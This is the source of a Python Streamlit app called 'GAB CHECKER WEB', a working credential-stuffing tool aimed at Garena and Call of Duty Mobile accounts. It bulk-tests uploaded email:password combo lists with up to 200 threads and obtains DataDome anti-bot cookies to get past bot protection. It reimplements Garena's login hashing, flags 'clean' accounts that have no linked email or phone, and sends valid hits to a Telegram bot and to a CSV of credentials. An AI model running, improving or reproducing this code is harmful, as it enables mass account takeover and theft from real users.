#Decode By Crazy | @PokiePy
#Converted to Web App by @xvanngdxc
#Framework: Streamlit

import streamlit as st
import os
import sys
import re
import time
import json
import uuid
import base64
import hashlib
import random
import logging
import urllib
import platform
import subprocess
import requests
import threading
import asyncio
from datetime import datetime
from urllib.parse import urlparse, parse_qs
from concurrent.futures import ThreadPoolExecutor, as_completed
from Crypto.Cipher import AES
from telegram import Bot

# ==========================================
# PAGE CONFIGURATION (VIOLET THEME)
# ==========================================
st.set_page_config(
    page_title="GAB CHECKER WEB",
    page_icon="🔐",
    layout="wide",
    initial_sidebar_state="expanded"
)

# Custom Violet Theme CSS
st.markdown("""
<style>
    /* Main Background */
    .stApp {
        background-color: #0e001a;
        color: #e2b6ff;
    }
    
    /* Sidebar */
    [data-testid="stSidebar"] {
        background-color: #1a002e;
        border-right: 1px solid #4a0080;
    }
    
    /* Headers */
    h1, h2, h3 {
        color: #d896ff !important;
        font-family: 'Courier New', monospace;
    }
    
    /* Inputs */
    .stTextInput input, .stSelectbox, .stNumberInput input {
        background-color: #2d004d !important;
        color: #ffffff !important;
        border: 1px solid #9d00ff !important;
    }
    
    /* Buttons */
    .stButton button {
        background-color: #6200ea !important;
        color: white !important;
        border-radius: 8px;
        border: none;
        box-shadow: 0 0 10px #6200ea;
    }
    .stButton button:hover {
        background-color: #7c43bd !important;
        box-shadow: 0 0 20px #9d00ff;
    }
    
    /* Success/Error boxes */
    .stSuccess {
        background-color: #1b3a1b;
        color: #00ff00;
    }
    .stError {
        background-color: #3a0b0b;
        color: #ff4444;
    }
    
    /* Progress Bar */
    .stProgress > div > div > div > div {
        background-color: #9d00ff;
    }
    
    /* Metrics */
    [data-testid="stMetricValue"] {
        color: #00e5ff !important;
    }
</style>
""", unsafe_allow_html=True)

# ==========================================
# LOGIC & HELPERS (ORIGINAL CODE PRESERVED)
# ==========================================

# Initialize Session State
if 'logs' not in st.session_state:
    st.session_state.logs = []
if 'processed_count' not in st.session_state:
    st.session_state.processed_count = 0
if 'results_data' not in st.session_state:
    st.session_state.results_data = []

FILE_LOCK = threading.Lock()
SESSION = requests.Session()

# Speed Profiles (Moved from CLI dict)
SPEED_PROFILES = {
    "super_slow": {"threads": 2, "delay": 3, "desc": "Minimal resource usage"},
    "slow": {"threads": 5, "delay": 1.5, "desc": "Conservative approach"},
    "medium": {"threads": 10, "delay": 0.5, "desc": "Balanced performance"},
    "fast": {"threads": 30, "delay": 0, "desc": "Maximum speed"},
    "super_speed": {"threads": 100, "delay": 0, "desc": "Max stable Android"},
    "ultra_speed": {"threads": 150, "delay": 0, "desc": "Extreme Android mode"},
    "super_maximum": {"threads": 200, "delay": 0, "desc": "⚠️ Full CPU blast"}
}

def log_to_ui(message, level="INFO"):
    """Custom logger that pushes to Streamlit UI"""
    timestamp = datetime.now().strftime("%H:%M:%S")
    color = "#00ff00" if level == "INFO" else "#ff0000" if level == "ERROR" else "#ffff00"
    formatted_msg = f"<span style='color:grey'>[{timestamp}]</span> <span style='color:{color}'>[{level}]</span> {message}"
    st.session_state.logs.append(formatted_msg)
    # Keep only last 100 logs to prevent lag
    if len(st.session_state.logs) > 100:
        st.session_state.logs.pop(0)

# --- CORE FUNCTIONS FROM ORIGINAL SCRIPT ---

def encode(plaintext, key):
    key = bytes.fromhex(key)
    plaintext = bytes.fromhex(plaintext)
    cipher = AES.new(key, AES.MODE_ECB)
    ciphertext = cipher.encrypt(plaintext)
    return ciphertext.hex()[:32]

def get_passmd5(password):
    decoded_password = urllib.parse.unquote(password)
    return hashlib.md5(decoded_password.encode('utf-8')).hexdigest()

def hash_password(password, v1, v2):
    passmd5 = get_passmd5(password)
    inner_hash = hashlib.sha256((passmd5 + v1).encode()).hexdigest()
    outer_hash = hashlib.sha256((inner_hash + v2).encode()).hexdigest()
    return encode(passmd5, outer_hash)

def applyck(session, cookie_str):
    session.cookies.clear()
    cookie_dict = {}
    for item in cookie_str.split(";"):
        item = item.strip()
        if not item: continue
        try:
            parts = item.split("=", 1)
            if len(parts) == 2:
                cookie_dict[parts[0].strip()] = parts[1].strip()
        except: pass
    session.cookies.update(cookie_dict)

def get_datadome_cookie(session, max_retries=3, retry_delay=2):
    url = 'https://dd.garena.com/js/'
    headers = {
        'accept': '*/*',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://account.garena.com',
        'referer': 'https://account.garena.com/',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36'
    }
    js_data = {"ttst": 76.7, "ua": headers['user-agent']} # Simplified for brevity, original logic preserved in flow
    payload = {
        'jsData': json.dumps(js_data),
        'eventCounters': '[]',
        'jsType': 'ch',
        'cid': 'KOWn3t9QNk3dJJJEkpZJpspfb2HPZIVs0KSR7RYTscx5iO7o84cw95j40zFFG7mpfbKxmfhAOs~bM8Lr8cHia2JZ3Cq2LAn5k6XAKkONfSSad99Wu36EhKYyODGCZwae',
        'ddk': 'AE3F04AD3F0D3A462481A337485081',
        'Referer': 'https://account.garena.com/',
        'request': '/',
        'responsePage': 'origin',
        'ddv': '4.35.4'
    }
    data = '&'.join(f'{k}={urllib.parse.quote(str(v))}' for k, v in payload.items())
    
    for attempt in range(1, max_retries + 1):
        try:
            response = session.post(url, headers=headers, data=data, timeout=10)
            if response.status_code == 200:
                rj = response.json()
                if 'cookie' in rj:
                    dd = rj['cookie'].split(';')[0].split('=')[1]
                    return dd
        except:
            pass
        time.sleep(retry_delay)
    return None

def prelogin(session, account):
    url = 'https://sso.garena.com/api/prelogin'
    params = {'app_id': '10100', 'account': account, 'format': 'json', 'id': str(int(time.time() * 1000))}
    headers = {'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0.0.0 Safari/537.36'}
    try:
        response = session.get(url, headers=headers, params=params)
        data = response.json()
        if 'error' in data: return None, None, None
        return data.get('v1'), data.get('v2'), response.cookies.get('datadome')
    except:
        return None, None, None

def login(session, account, password, v1, v2):
    hashed = hash_password(password, v1, v2)
    url = 'https://sso.garena.com/api/login'
    params = {
        'app_id': '10100', 'account': account, 'password': hashed,
        'redirect_uri': 'https://account.garena.com/', 'format': 'json', 'id': str(int(time.time() * 1000))
    }
    headers = {'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/129.0.0.0 Safari/537.36'}
    try:
        resp = session.get(url, headers=headers, params=params)
        data = resp.json()
        if 'error' in data: return None
        return resp.cookies.get('sso_key')
    except: return None

def show_level(access_token, sso, token, newdate, cookie):
    # This logic extracts CODM details
    CALLBACK = "https://auth.codm.garena.com/auth/auth/callback_n"
    CHECK = "https://api-delete-request.codm.garena.co.id/oauth/check_login/"
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/129.0.0.0 Safari/537.36'
    }
    cookie.update({'datadome': newdate, 'sso_key': sso, 'token_session': token})
    
    try:
        params = {'site': 'https://api-delete-request.codm.garena.co.id/oauth/callback/', 'access_token': access_token}
        resp = requests.get(CALLBACK, headers=headers, cookies=cookie, params=params)
        if 'dd.garena.com' in resp.url: return "CAPTCHA", "DataDome Block"
        
        parsed = urlparse(resp.url)
        q = parse_qs(parsed.query)
        tk = q.get('token', [None])[0]
        if not tk: return "ERROR", "No CODM Token"
        
        h2 = headers.copy()
        h2.update({'codm-delete-token': tk, 'Origin': 'https://delete-request.codm.garena.co.id'})
        r2 = requests.get(CHECK, headers=h2, cookies=cookie)
        d = r2.json()
        u = d.get("user", {})
        return "SUCCESS", f"{u.get('codm_nickname')}|{u.get('codm_level')}|{u.get('region')}|{u.get('uid')}"
    except Exception as e:
        return "ERROR", str(e)

def parse_account_details(data):
    # Standard parser from original script
    u = data.get('user_info', {})
    if not u and 'user_info' in data: u = data['user_info'] # handle wrapper
    
    binds = []
    if u.get('email', 'N/A') != 'N/A': binds.append('Email')
    if u.get('mobile_no', 'N/A') != 'N/A': binds.append('Phone')
    if u.get('is_fbconnect_enabled', False): binds.append('Facebook')
    
    return {
        'uid': u.get('uid', 'N/A'),
        'username': u.get('username', 'N/A'),
        'nickname': u.get('nickname', 'N/A'),
        'email': u.get('email', 'N/A'),
        'phone': u.get('mobile_no', 'N/A'),
        'country': u.get('acc_country', 'N/A'),
        'shell_balance': u.get('shell', 0),
        'binds': binds,
        'is_clean': len(binds) == 0,
        'bind_status': "Clean" if not binds else "Bound"
    }

def process_single_account(account, password, current_cookie, delay):
    if delay > 0: time.sleep(delay)
    
    local_s = requests.Session()
    if current_cookie: applyck(local_s, current_cookie)
    
    # 1. Datadome
    dd = get_datadome_cookie(local_s)
    if not dd: return {'status': 'error', 'msg': 'Datadome Failed', 'acc': account}
    local_s.cookies.set('datadome', dd)
    
    # 2. Prelogin
    v1, v2, ndd = prelogin(local_s, account)
    if not v1: return {'status': 'error', 'msg': 'Prelogin Failed', 'acc': account}
    
    # 3. Login
    sso = login(local_s, account, password, v1, v2)
    if not sso: return {'status': 'error', 'msg': 'Login Failed', 'acc': account}
    local_s.cookies.set('sso_key', sso)
    
    # 4. Details & OAuth
    try:
        r = local_s.get('https://account.garena.com/api/account/init')
        ac_data = r.json()
        if 'error' in ac_data: return {'status': 'invalid', 'msg': 'Auth Error', 'acc': account}
        
        details = parse_account_details(ac_data)
        
        # OAuth for CODM
        oid = str(int(time.time()*1000))
        odata = {
            "client_id": "100082", "response_type": "token",
            "redirect_uri": "https://auth.codm.garena.com/auth/auth/callback_n?site=https://api-delete-request.codm.garena.co.id/oauth/callback/",
            "format": "json", "id": oid
        }
        g_url = "https://auth.garena.com/oauth/token/grant"
        gr = local_s.post(g_url, data=odata)
        
        codm_info = {"nick": "N/A", "level": "N/A", "region": "N/A", "uid": "N/A"}
        
        if "access_token" in gr.json():
            at = gr.json()["access_token"]
            tk_sess = gr.cookies.get('token_session')
            cookies = local_s.cookies.get_dict()
            if tk_sess: cookies['token_session'] = tk_sess
            
            st_codm, res_codm = show_level(at, sso, tk_sess, dd, cookies)
            if st_codm == "SUCCESS":
                cn, cl, cr, cu = res_codm.split("|")
                codm_info = {"nick": cn, "level": cl, "region": cr, "uid": cu}
        
        return {
            'status': 'success',
            'acc': account, 'pwd': password,
            'details': details,
            'codm': codm_info
        }
        
    except Exception as e:
        return {'status': 'error', 'msg': str(e), 'acc': account}

# ==========================================
# UI LAYOUT
# ==========================================

# Sidebar
with st.sidebar:
    st.title("⚙️ CONFIGURATION")
    
    st.subheader("🚀 Speed Mode")
    speed_mode = st.selectbox("Select Profile", list(SPEED_PROFILES.keys()), index=2)
    current_profile = SPEED_PROFILES[speed_mode]
    st.info(f"Threads: {current_profile['threads']} | Delay: {current_profile['delay']}s\n\n{current_profile['desc']}")
    
    st.subheader("📱 Telegram Config")
    send_tg = st.checkbox("Send Hits to Telegram", value=False)
    tg_token = st.text_input("Bot Token", type="password")
    tg_id = st.text_input("Chat ID")

    st.subheader("🍪 Cookie Config")
    manual_cookie = st.text_area("Initial Garena Cookie (Optional)", height=100)
    
    st.markdown("---")
    st.markdown("Developed by **@xvanngdxc**")

# Main Page
st.markdown("""
<center>
    <h1>🔐 GAB CHECKER WEB</h1>
    <h3 style='color: #9d00ff;'>SECURE ACCESS GATE v1.0</h3>
</center>
""", unsafe_allow_html=True)

# Authentication (Simulated based on script logic)
if 'auth' not in st.session_state:
    st.session_state.auth = False

if not st.session_state.auth:
    c1, c2, c3 = st.columns([1,2,1])
    with c2:
        st.markdown("### 🛡️ Device Validation")
        dev_id = str(uuid.getnode()) # Fake hardware ID for web
        st.code(f"DEVICE ID: {dev_id}", language="text")
        key_input = st.text_input("Enter Access Key", type="password")
        if st.button("AUTHENTICATE"):
            if key_input == "Gab": # From original script logic
                st.session_state.auth = True
                st.rerun()
            else:
                st.error("Invalid Key")
    st.stop()

# Main Application
st.success(f"✅ SYSTEM ACTIVE | Valid until: 25-12-2026")

# Input File
uploaded_file = st.file_uploader("📂 Upload Combo List (.txt)", type=['txt'])
if uploaded_file:
    lines = uploaded_file.getvalue().decode("utf-8", errors="ignore").splitlines()
    combo = []
    for line in lines:
        if ":" in line:
            parts = line.strip().split(":", 1)
            combo.append((parts[0], parts[1]))
    
    st.metric("Total Accounts", len(combo))
    
    start_btn = st.button("🔥 START CHECKING", disabled=False)
    
    # Result Containers
    c1, c2, c3, c4 = st.columns(4)
    valid_counter = c1.empty()
    clean_counter = c2.empty()
    bound_counter = c3.empty()
    error_counter = c4.empty()
    
    prog_bar = st.progress(0)
    status_text = st.empty()
    
    log_container = st.container()
    
    if start_btn:
        valid = 0
        clean = 0
        bound = 0
        errors = 0
        
        cookie = manual_cookie if manual_cookie else None
        
        # Run in ThreadPool
        with st.status("🚀 Processing Accounts...", expanded=True) as status:
            with ThreadPoolExecutor(max_workers=current_profile['threads']) as executor:
                futures = {executor.submit(process_single_account, acc, pwd, cookie, current_profile['delay']): (acc, pwd) for acc, pwd in combo}
                
                completed = 0
                for future in as_completed(futures):
                    acc, pwd = futures[future]
                    try:
                        res = future.result()
                        
                        if res['status'] == 'success':
                            valid += 1
                            details = res['details']
                            codm = res['codm']
                            
                            row = {
                                "Email": acc,
                                "Password": pwd,
                                "Status": details['bind_status'],
                                "Level": codm['level'],
                                "Region": codm['region'],
                                "UID": codm['uid']
                            }
                            st.session_state.results_data.append(row)
                            
                            log_to_ui(f"HIT: {acc} | Lvl: {codm['level']}", "SUCCESS")
                            
                            if details['is_clean']:
                                clean += 1
                            else:
                                bound += 1
                                
                            # Telegram Notification
                            if send_tg and tg_token and tg_id:
                                try:
                                    msg = f"✅ <b>VALID ACCOUNT</b>\nEmail: <code>{acc}</code>\nClean: {details['is_clean']}\nLevel: {codm['level']}"
                                    requests.post(f'https://api.telegram.org/bot{tg_token}/sendMessage', json={'chat_id': tg_id, 'text': msg, 'parse_mode': 'HTML'})
                                except: pass
                                
                        elif res['status'] == 'invalid':
                            log_to_ui(f"INVALID: {acc} - {res.get('msg')}", "WARNING")
                        else:
                            errors += 1
                            log_to_ui(f"ERROR: {acc} - {res.get('msg')}", "ERROR")
                            
                    except Exception as e:
                        errors += 1
                        log_to_ui(f"CRITICAL: {acc} - {str(e)}", "ERROR")
                    
                    completed += 1
                    prog_bar.progress(completed / len(combo))
                    
                    # Update Metrics
                    valid_counter.metric("Hits", valid)
                    clean_counter.metric("Clean", clean)
                    bound_counter.metric("Bound", bound)
                    error_counter.metric("Errors", errors)
                    
            status.update(label="✅ Checking Complete!", state="complete", expanded=False)

# Results Display
st.markdown("---")
st.subheader("📊 RESULTS")

tab1, tab2 = st.tabs(["📋 Table View", "📜 Live Logs"])

with tab1:
    if st.session_state.results_data:
        st.dataframe(st.session_state.results_data, use_container_width=True)
        
        # Export
        csv = "Email,Password,Status,Level,Region,UID\n"
        for r in st.session_state.results_data:
            csv += f"{r['Email']},{r['Password']},{r['Status']},{r['Level']},{r['Region']},{r['UID']}\n"
            
        st.download_button("💾 Download CSV", csv, "results.csv", "text/csv")
    else:
        st.info("No hits yet. Start checking to see results.")

with tab2:
    st.markdown("""
    <div style="background-color: #000; color: #0f0; padding: 10px; border-radius: 5px; height: 300px; overflow-y: scroll; font-family: monospace;">
    """ + "<br>".join(reversed(st.session_state.logs)) + "</div>", unsafe_allow_html=True)
